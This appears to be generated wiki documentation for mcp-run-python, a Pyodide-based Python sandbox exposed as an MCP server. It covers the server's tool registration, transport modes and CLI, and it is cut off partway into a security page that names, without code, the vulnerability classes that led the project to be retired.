This document covers the MCP (Model Context Protocol) server implementation in the Deno/TypeScript layer, specifically the `McpServer` class, tool registration, session management, and transport handling implemented in [mcp_run_python/deno/src/main.ts](). 

For information about how Python code is prepared and passed to this server, see [Environment Preparation](#6.1). For details about the actual Python execution engine, see [Code Execution Engine](#6.3). For the Python-side interface that spawns this server, see [CLI Implementation](#6.5).

**Scope**: This page documents the server lifecycle, transport mechanisms (stdio, stateful HTTP, stateless HTTP), tool registration, request handling, and session management. The server acts as the bridge between MCP protocol clients and the Pyodide execution environment.

## Server Architecture Overview

The MCP server implementation consists of several layers that work together to provide a protocol-compliant interface for Python code execution.

```mermaid
graph TB
    subgraph "Entry Point"
        main["main()<br/>(main.ts:20)"]
    end
    
    subgraph "Server Creation"
        createServer["createServer()<br/>(main.ts:64)"]
        McpServer["McpServer<br/>(@modelcontextprotocol/sdk)"]
        RunCode["RunCode<br/>(runCode.ts)"]
    end
    
    subgraph "Transport Layer"
        StdioTransport["StdioServerTransport<br/>(main.ts:298)"]
        StatefulHTTP["StreamableHTTPServerTransport<br/>Stateful (main.ts:256)"]
        StatelessHTTP["StreamableHTTPServerTransport<br/>Stateless (main.ts:192)"]
    end
    
    subgraph "Tool Registration"
        run_python_code["run_python_code tool<br/>(main.ts:93)"]
        inputSchema["Input Schema:<br/>python_code, global_variables"]
        toolHandler["Tool Handler<br/>(main.ts:105)"]
    end
    
    subgraph "Modes"
        stdio["stdio mode<br/>(main.ts:28)"]
        streamable_http["streamable_http mode<br/>(main.ts:31)"]
        streamable_http_stateless["streamable_http_stateless mode<br/>(main.ts:35)"]
    end
    
    main --> stdio
    main --> streamable_http
    main --> streamable_http_stateless
    
    stdio --> runStdio["runStdio()<br/>(main.ts:296)"]
    streamable_http --> runStreamableHttp["runStreamableHttp()<br/>(main.ts:174)"]
    streamable_http_stateless --> runStreamableHttp
    
    runStdio --> createServer
    runStreamableHttp --> createServer
    
    createServer --> McpServer
    createServer --> RunCode
    createServer --> run_python_code
    
    run_python_code --> inputSchema
    run_python_code --> toolHandler
    toolHandler --> RunCode
    
    runStdio --> StdioTransport
    runStreamableHttp --> StatefulHTTP
    runStreamableHttp --> StatelessHTTP
    
    StdioTransport --> McpServer
    StatefulHTTP --> McpServer
    StatelessHTTP --> McpServer
```

**Sources**: [mcp_run_python/deno/src/main.ts:1-357]()

## Server Creation and Configuration

The `createServer()` function is the core factory that instantiates and configures the MCP server with the Python execution tool.

### Server Initialization

**Diagram: createServer() Component Configuration**

```mermaid
graph LR
    createServer["createServer(deps, returnMode)"]
    
    subgraph "Server Instance"
        McpServer["new McpServer()"]
        serverInfo["name: 'MCP Run Python'<br/>version: VERSION"]
        capabilities["capabilities:<br/>logging: {}"]
        instructions["instructions:<br/>'Call run_python_code tool'"]
    end
    
    subgraph "Tool Registration"
        registerTool["server.registerTool()"]
        toolName["'run_python_code'"]
        toolSchema["inputSchema:<br/>python_code: string<br/>global_variables: record"]
        toolHandler["async handler function"]
    end
    
    subgraph "Logging"
        SetLevelRequestSchema["SetLevelRequestSchema handler"]
        logLevel["setLogLevel variable"]
    end
    
    subgraph "Execution Engine"
        RunCodeInstance["new RunCode()"]
    end
    
    createServer --> RunCodeInstance
    createServer --> McpServer
    McpServer --> serverInfo
    McpServer --> capabilities
    McpServer --> instructions
    
    createServer --> SetLevelRequestSchema
    SetLevelRequestSchema --> logLevel
    
    createServer --> registerTool
    registerTool --> toolName
    registerTool --> toolSchema
    registerTool --> toolHandler
    
    toolHandler --> RunCodeInstance
    toolHandler --> logLevel
```

**Sources**: [mcp_run_python/deno/src/main.ts:64-125]()

### Server Metadata

The server is initialized with specific metadata that identifies it to MCP clients:

| Property | Value | Line Reference |
|----------|-------|----------------|
| Name | `"MCP Run Python"` | [main.ts:68]() |
| Version | `VERSION` (currently `"0.0.13"`) | [main.ts:18,69]() |
| Instructions | `"Call the \"run_python_code\" tool with the Python code to run."` | [main.ts:72]() |
| Capabilities | `{ logging: {} }` | [main.ts:74]() |

**Sources**: [mcp_run_python/deno/src/main.ts:66-77]()

## Tool Registration

The server registers a single tool, `run_python_code`, which is the primary interface for executing Python code.

### Tool Schema Definition

**Diagram: run_python_code Tool Structure**

```mermaid
graph TB
    tool["run_python_code tool"]
    
    subgraph "Tool Metadata"
        name["name: 'run_python_code'"]
        title["title: 'Run Python code'"]
        description["description: Tool to execute Python code..."]
    end
    
    subgraph "Input Schema (Zod)"
        python_code["python_code<br/>type: z.string()<br/>description: 'Python code to run'"]
        global_variables["global_variables<br/>type: z.record(z.string(), z.any())<br/>default: {}<br/>description: 'Map of global variables...'"]
    end
    
    subgraph "Handler Function"
        handler["async handler(input)"]
        logPromises["logPromises: Promise<void>[]"]
        runCodeCall["await runCode.run()"]
        sendLogging["server.sendLoggingMessage()"]
        formatResult["returnMode === 'xml' ? asXml() : asJson()"]
    end
    
    subgraph "Return Value"
        ToolResult["ToolResult"]
        TextContent["content: [TextContent]"]
    end
    
    tool --> name
    tool --> title
    tool --> description
    tool --> python_code
    tool --> global_variables
    tool --> handler
    
    handler --> logPromises
    handler --> runCodeCall
    handler --> sendLogging
    handler --> formatResult
    handler --> ToolResult
    ToolResult --> TextContent
```

**Sources**: [mcp_run_python/deno/src/main.ts:93-123]()

### Tool Input Validation

The tool uses Zod schemas for runtime type validation:

```typescript
inputSchema: {
  python_code: z.string().describe('Python code to run'),
  global_variables: z.record(z.string(), z.any()).default({}).describe(
    'Map of global variables in context when the code is executed',
  ),
}
```

**Sources**: [mcp_run_python/deno/src/main.ts:98-103]()

### Tool Handler Implementation

The handler function at [main.ts:105-122]() performs the following steps:

1. **Initialize log collection**: Creates an array `logPromises` to track logging operations
2. **Execute Python code**: Calls `runCode.run()` with dependencies, logging callback, code file, global variables, and return mode
3. **Filter and send logs**: Compares log levels using `LogLevels` array and sends messages via `server.sendLoggingMessage()`
4. **Wait for logs**: Awaits all log promises with `Promise.all(logPromises)`
5. **Format result**: Converts result to XML or JSON based on `returnMode` parameter
6. **Return content**: Wraps formatted result in a `TextContent` object

**Sources**: [mcp_run_python/deno/src/main.ts:105-122]()

### Logging Level Management

The server implements dynamic logging level control through the MCP protocol:

| Component | Purpose | Line Reference |
|-----------|---------|----------------|
| `setLogLevel` variable | Stores current logging level (default: `'emergency'`) | [main.ts:86]() |
| `SetLevelRequestSchema` handler | Updates `setLogLevel` when client requests level change | [main.ts:88-91]() |
| `LogLevels` array | Ordered list for level comparison | [main.ts:345-354]() |
| Level check | `LogLevels.indexOf(level) >= LogLevels.indexOf(setLogLevel)` | [main.ts:110]() |

**Sources**: [mcp_run_python/deno/src/main.ts:86-91,110-112,345-354]()

## Transport Modes

The server supports three transport modes, each suited for different deployment scenarios.

### Transport Mode Selection

**Diagram: Transport Mode Routing**

```mermaid
graph TB
    main["main() entry point"]
    args["Deno.args"]
    
    subgraph "Command Modes"
        stdio_cmd["args[0] === 'stdio'"]
        http_cmd["args[0] === 'streamable_http'"]
        http_stateless_cmd["args[0] === 'streamable_http_stateless'"]
        example_cmd["args[0] === 'example'"]
        noop_cmd["args[0] === 'noop'"]
    end
    
    subgraph "Transport Implementations"
        runStdio["runStdio(deps, returnMode)"]
        runStreamableHttp_stateful["runStreamableHttp(port, deps, returnMode, false)"]
        runStreamableHttp_stateless["runStreamableHttp(port, deps, returnMode, true)"]
    end
    
    subgraph "Utility Modes"
        example["example(deps)"]
        installDeps["installDeps(deps)"]
    end
    
    main --> args
    args --> stdio_cmd
    args --> http_cmd
    args --> http_stateless_cmd
    args --> example_cmd
    args --> noop_cmd
    
    stdio_cmd --> runStdio
    http_cmd --> runStreamableHttp_stateful
    http_stateless_cmd --> runStreamableHttp_stateless
    example_cmd --> example
    noop_cmd --> installDeps
```

**Sources**: [mcp_run_python/deno/src/main.ts:20-59]()

### Stdio Transport

The stdio transport uses the `StdioServerTransport` class from the MCP SDK, which communicates via standard input/output streams.

**Implementation**:
```typescript
async function runStdio(deps: string[], returnMode: string) {
  const mcpServer = createServer(deps, returnMode)
  const transport = new StdioServerTransport()
  await mcpServer.connect(transport)
}
```

**Characteristics**:
- Simplest transport mode
- Communication via process stdin/stdout
- No session management required
- Used for subprocess-based integration (e.g., with Pydantic AI)
- Single client per server instance

**Sources**: [mcp_run_python/deno/src/main.ts:296-300]()

### Stateful HTTP Transport

The stateful HTTP mode implements session management, allowing multiple requests to share state across a persistent connection.

**Diagram: Stateful HTTP Request Flow**

```mermaid
sequenceDiagram
    participant Client
    participant HTTPServer["HTTP Server<br/>(createStatefulHttpServer)"]
    participant Transport["StreamableHTTPServerTransport"]
    participant McpServer["McpServer"]
    participant transports["transports dictionary"]
    
    Note over HTTPServer,transports: Initialization
    HTTPServer->>McpServer: createServer(deps, returnMode)
    HTTPServer->>transports: {} (empty dictionary)
    
    Note over Client,transports: First Request (Initialize)
    Client->>HTTPServer: POST /mcp<br/>(no session ID, isInitializeRequest)
    HTTPServer->>Transport: new StreamableHTTPServerTransport()
    Transport->>Transport: sessionId = randomUUID()
    Transport->>transports: store transport by sessionId
    HTTPServer->>McpServer: connect(transport)
    HTTPServer->>Transport: handleRequest(req, res, body)
    Transport-->>Client: Response with mcp-session-id header
    
    Note over Client,transports: Subsequent Requests
    Client->>HTTPServer: POST /mcp<br/>(with mcp-session-id header)
    HTTPServer->>transports: lookup transport by sessionId
    HTTPServer->>Transport: handleRequest(req, res, body)
    Transport->>McpServer: process tool call
    McpServer-->>Transport: result
    Transport-->>Client: Response
    
    Note over Client,transports: Server-to-Client Notifications
    Client->>HTTPServer: GET /mcp<br/>(with mcp-session-id header)
    HTTPServer->>transports: lookup transport by sessionId
    HTTPServer->>Transport: handleRequest(req, res)
    Transport-->>Client: Notifications (if any)
    
    Note over Client,transports: Session Termination
    Client->>HTTPServer: DELETE /mcp<br/>(with mcp-session-id header)
    HTTPServer->>transports: lookup transport by sessionId
    HTTPServer->>Transport: handleRequest(req, res)
    Transport->>transports: delete transports[sessionId]
    Transport-->>Client: Confirmation
```

**Sources**: [mcp_run_python/deno/src/main.ts:214-291]()

#### Session Management Implementation

The stateful server maintains a mapping of session IDs to transport instances:

| Component | Purpose | Line Reference |
|-----------|---------|----------------|
| `transports` dictionary | Maps `sessionId` to `StreamableHTTPServerTransport` | [main.ts:218]() |
| `randomUUID()` | Generates unique session IDs | [main.ts:6,257]() |
| `onsessioninitialized` callback | Stores transport when session is created | [main.ts:258-261]() |
| `onclose` callback | Cleans up session when transport closes | [main.ts:265-269]() |
| `isInitializeRequest()` | Checks if request is an initialization request | [main.ts:10,254]() |

**Sources**: [mcp_run_python/deno/src/main.ts:214-291]()

#### HTTP Method Handling

The stateful server handles three HTTP methods:

**POST /mcp**: Initialize new session or execute in existing session
- Without `mcp-session-id` header + `isInitializeRequest(body)`: Creates new session
- With valid `mcp-session-id` header: Reuses existing transport
- Invalid/missing session: Returns 400 Bad Request

**GET /mcp**: Retrieve server-to-client notifications
- Requires valid `mcp-session-id` header
- Used for long-polling notifications from server to client

**DELETE /mcp**: Terminate session
- Requires valid `mcp-session-id` header
- Triggers transport cleanup via `onclose` callback

**Sources**: [mcp_run_python/deno/src/main.ts:244-289]()

### Stateless HTTP Transport

The stateless HTTP mode creates a new server and transport for each request, providing isolation at the cost of efficiency.

**Implementation**:
```typescript
function createStatelessHttpServer(deps: string[], returnMode: string): http.Server {
  return http.createServer(async (req, res) => {
    if (url.pathname !== '/mcp') {
      httpSetTextResponse(res, 404, 'Page not found')
      return
    }
    
    const mcpServer = createServer(deps, returnMode)
    const transport: StreamableHTTPServerTransport = new StreamableHTTPServerTransport({
      sessionIdGenerator: undefined,
    })
    
    res.on('close', () => {
      transport.close()
      mcpServer.close()
    })
    
    await mcpServer.connect(transport)
    const body = req.method === 'POST' ? await httpGetBody(req) : undefined
    await transport.handleRequest(req, res, body)
  })
}
```

**Characteristics**:
- Creates new `McpServer` and `StreamableHTTPServerTransport` per request
- No session state maintained between requests
- `sessionIdGenerator: undefined` disables session tracking
- Cleans up server and transport on response completion
- Simpler deployment model, but higher overhead

**Sources**: [mcp_run_python/deno/src/main.ts:181-212]()

### Transport Comparison

| Aspect | Stdio | Stateful HTTP | Stateless HTTP |
|--------|-------|---------------|----------------|
| **Session State** | Implicit (process lifetime) | Explicit (session IDs) | None (per-request) |
| **Client Connection** | 1:1 (one client) | 1:N (multiple clients) | 1:N (multiple clients) |
| **Overhead** | Low | Medium | High |
| **Server-to-Client Notifications** | Yes | Yes (via GET) | No |
| **Deployment Complexity** | Simple | Medium | Simple |
| **Use Case** | Local/subprocess | Remote persistent | Remote stateless |
| **Implementation** | [main.ts:296-300]() | [main.ts:214-291]() | [main.ts:181-212]() |

**Sources**: [mcp_run_python/deno/src/main.ts:181-300]()

## HTTP Server Utilities

The implementation includes several utility functions for HTTP request/response handling.

### HTTP Helper Functions

**Diagram: HTTP Utility Functions**

```mermaid
graph TB
    subgraph "Request Processing"
        httpGetUrl["httpGetUrl(req)<br/>(main.ts:130)"]
        httpGetBody["httpGetBody(req)<br/>(main.ts:137)"]
        URL["returns: URL object"]
        JSON_Body["returns: Promise<JSON>"]
    end
    
    subgraph "Response Formatting"
        httpSetTextResponse["httpSetTextResponse(res, status, text)<br/>(main.ts:151)"]
        httpSetJsonResponse["httpSetJsonResponse(res, status, text, code)<br/>(main.ts:157)"]
        TextPlain["Content-Type: text/plain"]
        ApplicationJson["Content-Type: application/json"]
        JSONRPCError["JSON-RPC 2.0 error format"]
    end
    
    httpGetUrl --> URL
    httpGetBody --> JSON_Body
    
    httpSetTextResponse --> TextPlain
    httpSetJsonResponse --> ApplicationJson
    httpSetJsonResponse --> JSONRPCError
```

**Sources**: [mcp_run_python/deno/src/main.ts:130-169]()

### Request Body Parsing

The `httpGetBody()` function accumulates chunks from the request stream and parses them as JSON:

```typescript
function httpGetBody(req: http.IncomingMessage): Promise<JSON> {
  return new Promise((resolve) => {
    const bodyParts: any[] = []
    let body
    req.on('data', (chunk) => {
      bodyParts.push(chunk)
    }).on('end', () => {
      body = Buffer.concat(bodyParts).toString()
      resolve(JSON.parse(body))
    })
  })
}
```

**Sources**: [mcp_run_python/deno/src/main.ts:137-149]()

### Error Response Formatting

The server provides JSON-RPC 2.0 compliant error responses:

```typescript
{
  jsonrpc: '2.0',
  error: {
    code: code,     // e.g., -32603 for internal error, -32000 for bad request
    message: text,
  },
  id: null,
}
```

Common error codes:
- `-32603`: Internal server error (used at [main.ts:208]())
- `-32000`: Bad Request / Custom error (used at [main.ts:273]())

**Sources**: [mcp_run_python/deno/src/main.ts:157-169,208,273]()

## Server Lifecycle

The server lifecycle varies by transport mode, but follows a consistent pattern.

**Diagram: Server Lifecycle Phases**

```mermaid
stateDiagram-v2
    [*] --> Initialization
    
    Initialization --> DepInstallation: installDeps(deps)
    DepInstallation --> ServerCreation: deps installed
    ServerCreation --> TransportSetup: createServer(deps, returnMode)
    TransportSetup --> Connected: mcpServer.connect(transport)
    
    Connected --> Listening: stdio: await connection<br/>HTTP: server.listen(port)
    
    Listening --> Processing: Client connects
    Processing --> Listening: Request complete
    Processing --> Processing: Multiple requests
    
    Listening --> Cleanup: Server shutdown
    Cleanup --> [*]: transport.close()<br/>mcpServer.close()
    
    note right of DepInstallation
        Runs once during
        environment preparation
    end note
    
    note right of Processing
        Handles MCP protocol:
        - initialize
        - list_tools
        - call_tool
        - set_logging_level
    end note
```

**Sources**: [mcp_run_python/deno/src/main.ts:20-315]()

### Initialization Phase

During initialization, the server performs the following steps:

1. **Parse arguments**: Extract mode, dependencies, return mode, and port from `Deno.args`
2. **Route to handler**: Dispatch to appropriate transport mode function
3. **Install dependencies** (if `noop` mode): Run `installDeps()` to prepare Pyodide environment
4. **Create server**: Call `createServer()` to instantiate `McpServer` with registered tools
5. **Create transport**: Instantiate appropriate transport (stdio/HTTP)
6. **Connect**: Call `mcpServer.connect(transport)` to establish protocol connection

**Sources**: [mcp_run_python/deno/src/main.ts:20-59,296-300]()

### Request Processing Phase

Once connected, the server enters a request processing loop:

**Stdio Mode**:
- Reads MCP protocol messages from stdin
- Writes responses to stdout
- Continues until process termination

**HTTP Modes**:
- Listens on specified port (default: 3001)
- Accepts HTTP requests at `/mcp` endpoint
- Routes requests to transport's `handleRequest()` method
- Manages sessions (stateful mode) or creates per-request instances (stateless mode)

**Sources**: [mcp_run_python/deno/src/main.ts:174-291,296-300]()

### Cleanup Phase

Cleanup occurs when:
- **Stdio**: Process receives termination signal
- **Stateful HTTP**: Client sends DELETE request or connection closes
- **Stateless HTTP**: Response completes (automatic via `res.on('close')` handler)

Cleanup actions:
1. Close transport: `transport.close()`
2. Close server: `mcpServer.close()` (stateless mode only)
3. Remove session: `delete transports[sessionId]` (stateful mode only)

**Sources**: [mcp_run_python/deno/src/main.ts:196-199,265-269]()

## Testing and Verification

The test suite verifies server functionality across all transport modes using a parametrized fixture.

### Test Transport Parametrization

The `run_mcp_session` fixture at [tests/test_mcp_servers.py:25-56]() parametrizes over all three transport modes:

```python
@pytest.fixture(name='run_mcp_session', params=['stdio', 'streamable_http', 'streamable_http_stateless'])
def fixture_run_mcp_session(request: pytest.FixtureRequest) -> ...:
    @asynccontextmanager
    async def run_mcp(deps: list[str]) -> AsyncIterator[ClientSession]:
        if request.param == 'stdio':
            # stdio transport setup
        else:
            # HTTP transport setup (stateful or stateless)
```

**Sources**: [tests/test_mcp_servers.py:25-56]()

### Test Coverage

The test suite validates:

| Test | Purpose | Line Reference |
|------|---------|----------------|
| `test_list_tools` | Verifies tool registration and schema | [test_mcp_servers.py:75-100]() |
| `test_run_python_code` | Tests code execution with various dependencies | [test_mcp_servers.py:103-193]() |
| `test_install_run_python_code` | Validates dependency installation and logging | [test_mcp_servers.py:195-229]() |

**Example test execution verification**:
```python
async with run_mcp_session(['numpy']) as mcp_session:
    await mcp_session.initialize()
    result = await mcp_session.call_tool('run_python_code', {
        'python_code': 'import numpy\nnumpy.array([1, 2, 3])'
    })
    assert len(result.content) == 1
    assert isinstance(result.content[0], types.TextContent)
```

**Sources**: [tests/test_mcp_servers.py:180-193]()

### HTTP Server Wait Logic

For HTTP transport tests, the suite implements a polling mechanism to wait for server availability:

```python
async def wait_for_server(url: str, timeout: float):
    sleep = 0.1
    steps = int(timeout / sleep)
    async with AsyncClient() as client:
        for _ in range(steps):
            try:
                await client.get(url, timeout=0.01)
            except HTTPError:
                await asyncio.sleep(sleep)
            else:
                return
    raise TimeoutError(f'URL {url} did not become available within {timeout} seconds')
```

**Sources**: [tests/test_mcp_servers.py:59-72]()

## Integration with Other Components

The MCP server integrates with several other system components.

**Diagram: Component Integration**

```mermaid
graph TB
    subgraph "Python Orchestration Layer"
        async_prepare_deno_env["async_prepare_deno_env()<br/>(main.py)"]
        code_sandbox["code_sandbox<br/>(code_sandbox.py)"]
        cli_logic["cli_logic()<br/>(_cli.py)"]
    end
    
    subgraph "MCP Server (main.ts)"
        createServer_int["createServer()"]
        McpServer_int["McpServer"]
        runStdio_int["runStdio()"]
        runStreamableHttp_int["runStreamableHttp()"]
    end
    
    subgraph "Execution Engine"
        RunCode_int["RunCode<br/>(runCode.ts)"]
        Pyodide_int["Pyodide runtime"]
    end
    
    async_prepare_deno_env --> |spawns subprocess| runStdio_int
    code_sandbox --> async_prepare_deno_env
    cli_logic --> runStdio_int
    cli_logic --> runStreamableHttp_int
    
    runStdio_int --> createServer_int
    runStreamableHttp_int --> createServer_int
    
    createServer_int --> McpServer_int
    createServer_int --> RunCode_int
    
    McpServer_int --> |tool calls| RunCode_int
    RunCode_int --> Pyodide_int
```

**Sources**: [mcp_run_python/deno/src/main.ts:64-300]()

### Upstream Integration Points

**From Python Layer**:
- [Environment Preparation](#6.1) spawns the Deno process with appropriate arguments
- [CLI Implementation](#6.5) determines transport mode and port configuration
- `code_sandbox` wrapper manages server lifecycle automatically

### Downstream Integration Points

**To Execution Engine**:
- Server instantiates `RunCode` class at [main.ts:65]()
- Tool handler calls `runCode.run()` at [main.ts:107-117]()
- Logging callbacks forward messages from `RunCode` to MCP clients

**Sources**: [mcp_run_python/deno/src/main.ts:65,107-117]()

---

# Page: CLI Implementation

# CLI Interface

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/_cli.py](mcp_run_python/_cli.py)
- [tests/test_cli.py](tests/test_cli.py)

</details>



## Purpose and Scope

This document describes the command-line interface implementation for mcp-run-python, which serves as the primary entry point for users running the MCP server from a terminal. The CLI handles argument parsing, mode selection (stdio, streamable-http, or example), and invokes the underlying server infrastructure.

For information about the server implementation that the CLI invokes, see [MCP Server Implementation](#5.4). For details on how the Deno environment is prepared before server startup, see [Environment Preparation](#5.2). For API usage patterns that bypass the CLI entirely, see [Code Sandbox API](#3.1) and [Direct MCP Client Integration](#3.3).

## Entry Points

The CLI provides two primary entry points for launching the mcp-run-python server:

### Command-Line Entry Point

The `cli()` function at [mcp_run_python/_cli.py:12-13]() serves as the main entry point when the package is installed and invoked via the `mcp-run-python` command. This function delegates to `cli_logic()` and exits with the appropriate return code.

### Module Entry Point

The [mcp_run_python/__main__.py]() file enables running the CLI via `python -m mcp_run_python`. This module imports and invokes the `cli()` function, providing an alternative invocation method when the package is not installed as a command-line tool.

```mermaid
graph LR
    User["User Terminal"]
    
    subgraph "Entry Points"
        CMD["mcp-run-python command"]
        MODULE["python -m mcp_run_python"]
    end
    
    subgraph "_cli.py"
        CLI_FUNC["cli()"]
        CLI_LOGIC["cli_logic()"]
    end
    
    subgraph "__main__.py"
        MAIN["__main__.py imports"]
    end
    
    User --> CMD
    User --> MODULE
    
    CMD --> CLI_FUNC
    MODULE --> MAIN
    MAIN --> CLI_FUNC
    
    CLI_FUNC --> CLI_LOGIC
```

**Diagram: CLI Entry Point Flow**

Sources: [mcp_run_python/_cli.py:12-13](), [mcp_run_python/__main__.py:1-6]()

## Command-Line Arguments

The CLI uses Python's `argparse` module to define and parse command-line arguments. The argument parser is configured at [mcp_run_python/_cli.py:18-36]().

### Argument Definitions

| Argument | Type | Required | Default | Description |
|----------|------|----------|---------|-------------|
| `mode` | Positional choice | Yes | None | Server mode: `stdio`, `streamable-http`, or `example` |
| `--port` | Integer | No | 3001 | Port number for HTTP mode |
| `--deps` / `--dependencies` | String | No | None | Comma-separated list of Python packages to install |
| `--disable-networking` | Flag | No | False | Disable network access during code execution |
| `--verbose` | Flag | No | False | Enable debug-level logging output |
| `--version` | Flag | No | False | Display version information and exit |

### Mode Argument

The `mode` positional argument accepts three values that determine how the MCP server operates:

- **`stdio`**: Communicates via standard input/output streams, suitable for subprocess integration
- **`streamable-http`**: Runs an HTTP server for remote protocol access
- **`example`**: Demonstrates server functionality (mode implementation varies)

The mode value is validated through `argparse.choices` at [mcp_run_python/_cli.py:32-36]() and later transformed from kebab-case to snake_case before passing to `run_mcp_server()`.

### Dependencies Flag

The `--deps` flag allows users to pre-install Python packages in the sandbox environment. The value is split on commas to produce a list of package names at [mcp_run_python/_cli.py:49](). This list is passed to the `run_mcp_server()` function for installation via micropip.

Example usage:
```bash
mcp-run-python stdio --deps numpy,pandas,requests
```

### Network Control Flag

The `--disable-networking` flag controls whether executed Python code can make network requests. When specified, the flag sets `allow_networking=False` in the server invocation at [mcp_run_python/_cli.py:52](). Network access control is enforced by the Pyodide sandbox environment. For details on the security model, see [Networking Control](#6.2).

Sources: [mcp_run_python/_cli.py:18-36]()

## Argument Processing Flow

The `cli_logic()` function orchestrates argument parsing, validation, and server invocation. The function signature at [mcp_run_python/_cli.py:16]() accepts an optional `args_list` parameter, allowing the CLI to be tested programmatically without relying on `sys.argv`.

```mermaid
graph TB
    Start["cli_logic() invoked"]
    
    subgraph "Argument Parsing"
        Parser["ArgumentParser.parse_args()"]
        Args["Parsed args object"]
    end
    
    subgraph "Version Check"
        VersionCheck{"args.version?"}
        PrintVersion["Print version string"]
        Exit0["Return 0"]
    end
    
    subgraph "Mode Check"
        ModeCheck{"args.mode set?"}
        ParserError["parser.error('Mode is required')"]
    end
    
    subgraph "Logging Setup"
        LogConfig["logging.basicConfig()"]
        VerboseCheck{"args.verbose?"}
        DebugLevel["level=DEBUG"]
        InfoLevel["level=INFO"]
    end
    
    subgraph "Dependency Processing"
        DepsSplit["Split args.deps on comma"]
        DepsList["deps: list[str]"]
    end
    
    subgraph "Server Invocation"
        RunServer["run_mcp_server()"]
        ReturnCode["Return server exit code"]
    end
    
    Start --> Parser
    Parser --> Args
    Args --> VersionCheck
    
    VersionCheck -->|True| PrintVersion
    PrintVersion --> Exit0
    
    VersionCheck -->|False| ModeCheck
    ModeCheck -->|False| ParserError
    ModeCheck -->|True| LogConfig
    
    LogConfig --> VerboseCheck
    VerboseCheck -->|True| DebugLevel
    VerboseCheck -->|False| InfoLevel
    
    DebugLevel --> DepsSplit
    InfoLevel --> DepsSplit
    
    DepsSplit --> DepsList
    DepsList --> RunServer
    RunServer --> ReturnCode
```

**Diagram: Argument Processing Control Flow**

Sources: [mcp_run_python/_cli.py:16-60]()

## Logging Configuration

The CLI configures Python's logging system at [mcp_run_python/_cli.py:43-47]() based on the `--verbose` flag. When verbose mode is enabled, the log level is set to `DEBUG`; otherwise, it defaults to `INFO`. All log messages are directed to `sys.stderr` to avoid interfering with stdio-mode communication on stdout.

### Dependency Installation Logging

The CLI defines a custom log handler function `deps_log_handler()` at [mcp_run_python/_cli.py:65-71]() that processes log messages from the dependency installation phase. This handler receives log level and message parameters and routes them to a dedicated logger named `'mcp-run-python-install'`.

The handler maps three logging levels:
- `'debug'` → `logger.debug()`
- `'info'` → `logger.info()`
- Any other level → `logger.warning()`

All messages are prefixed with `'install: '` to distinguish dependency installation logs from server operation logs.

Sources: [mcp_run_python/_cli.py:43-47](), [mcp_run_python/_cli.py:62-71]()

## Integration with Server Layer

The CLI delegates server execution to the `run_mcp_server()` function imported from the `main` module at [mcp_run_python/_cli.py:9](). This function call occurs at [mcp_run_python/_cli.py:50-56]() and passes the following parameters:

```mermaid
graph LR
    subgraph "CLI Arguments"
        Mode["args.mode"]
        Port["args.port"]
        Deps["args.deps"]
        DisableNet["args.disable_networking"]
    end
    
    subgraph "Transformation Layer"
        ModeTransform["Replace '-' with '_'"]
        DepsSplit["Split on comma"]
        NetworkInvert["Invert boolean"]
    end
    
    subgraph "run_mcp_server() Parameters"
        ModeParam["mode: str"]
        PortParam["http_port: int | None"]
        DepsParam["dependencies: list[str]"]
        NetworkParam["allow_networking: bool"]
        LogParam["deps_log_handler: callable"]
    end
    
    Mode --> ModeTransform
    ModeTransform --> ModeParam
    
    Port --> PortParam
    
    Deps --> DepsSplit
    DepsSplit --> DepsParam
    
    DisableNet --> NetworkInvert
    NetworkInvert --> NetworkParam
    
    LogParam -.->|"defined in _cli.py"| LogParam
```

**Diagram: CLI to Server Parameter Mapping**

### Parameter Transformation

The CLI performs the following transformations before invoking the server:

1. **Mode**: Converts kebab-case to snake_case (e.g., `'streamable-http'` → `'streamable_http'`) at [mcp_run_python/_cli.py:51]()
2. **Network Flag**: Inverts the `--disable-networking` flag to produce `allow_networking` parameter at [mcp_run_python/_cli.py:52]()
3. **Dependencies**: Splits comma-separated string into a list, defaulting to empty list if not provided at [mcp_run_python/_cli.py:49]()
4. **Port**: Passed directly as `http_port` parameter
5. **Log Handler**: Passes the `deps_log_handler` function reference

### Return Code Handling

The `run_mcp_server()` function returns an integer exit code, which is propagated back through `cli_logic()` and ultimately to `cli()`, which calls `sys.exit()` with this value at [mcp_run_python/_cli.py:13](). This ensures the process exits with the appropriate status code for shell integration.

Sources: [mcp_run_python/_cli.py:9](), [mcp_run_python/_cli.py:50-57]()

## Version Information

The CLI imports the package version from the module's `__init__.py` at [mcp_run_python/_cli.py:8](). When the `--version` flag is provided, the CLI prints the version string and exits immediately with status code 0 at [mcp_run_python/_cli.py:39-41]().

The version string format is:
```
mcp-run-python <version>
```

The version is also displayed in the argument parser's description at [mcp_run_python/_cli.py:20](), providing context when users invoke `--help`.

Sources: [mcp_run_python/_cli.py:8](), [mcp_run_python/_cli.py:20](), [mcp_run_python/_cli.py:39-41]()

## Error Handling

The CLI employs `argparse`'s built-in error handling for invalid arguments. When required arguments are missing or invalid values are provided, `argparse` automatically prints an error message and exits with status code 2.

The CLI adds an explicit check for the `mode` argument at [mcp_run_python/_cli.py:58-59](). If `--version` is not specified and no mode is provided, the parser raises an error with the message `'Mode is required'`. This ensures that users receive clear feedback when attempting to start the server without specifying an operating mode.

Sources: [mcp_run_python/_cli.py:58-59]()

---

# Page: Security and Sandboxing

# Security and Sandboxing

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [mcp_run_python/deno/src/runCode.ts](mcp_run_python/deno/src/runCode.ts)
- [mcp_run_python/main.py](mcp_run_python/main.py)

</details>



## Project Retirement Notice

**⚠️ CRITICAL: This project has been retired due to fundamental security vulnerabilities.**

As documented in page 2 (Important Security Notice), mcp-run-python cannot safely execute untrusted code. The system has been superseded by [Monty](https://github.com/pydantic/monty), which provides better security, lower latency, and improved OS communication.

This document describes the security mechanisms that were implemented, their intended protections, and most importantly, their **critical limitations and vulnerabilities** that led to project retirement.

---

## Critical Security Vulnerabilities

The following vulnerabilities cannot be mitigated within the current architecture:

**Title: Critical Security Vulnerabilities in mcp-run-python**

```mermaid
graph TB
    PyodideCode["Python Code in Pyodide"]
    
    subgraph "Vulnerability 1: JavaScript Execution"
        JSExec["pyodide.runJs() / js.eval()"]
        DenoRuntime["Deno Runtime Access"]
        FilesystemAccess["Read/Write Files"]
    end
    
    subgraph "Vulnerability 2: Runtime Tainting"
        GlobalMod["Modify Global Objects"]
        PrototypePollution["Prototype Pollution"]
        FutureExec["Control Future Executions"]
    end
    
    subgraph "Vulnerability 3: Resource Exhaustion"
